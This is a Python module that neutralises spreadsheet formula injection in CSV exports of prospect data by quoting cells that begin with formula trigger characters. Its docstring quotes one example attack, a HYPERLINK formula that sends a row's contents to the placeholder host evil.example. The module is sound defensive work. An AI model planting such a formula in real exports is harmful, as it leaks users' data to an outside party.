"""Spreadsheet formula injection guard for CSV exports.

Prospect names, titles, notes and rep feedback come from imports, vendors and
reps. Excel and Google Sheets run a cell that starts with = + - @ (or a tab /
carriage return before one) as a formula when the export is opened — e.g.
``=HYPERLINK("https://evil.example/?"&A2, "Click")`` leaks the row, and DDE
payloads can launch programs. Prefixing a single quote makes the app show the
value as plain text. Re-imports are unaffected where it matters: the phone
normaliser already strips any leading non-digit.
"""
from __future__ import annotations

from typing import Any

_FORMULA_TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def neutralize_csv_cell(value: Any) -> Any:
    """``value`` with a leading single quote if a spreadsheet would run it."""
    if isinstance(value, str) and value.startswith(_FORMULA_TRIGGERS):
        return "'" + value
    return value


def neutralize_csv_row(row: dict[str, Any]) -> dict[str, Any]:
    return {key: neutralize_csv_cell(value) for key, value in row.items()}
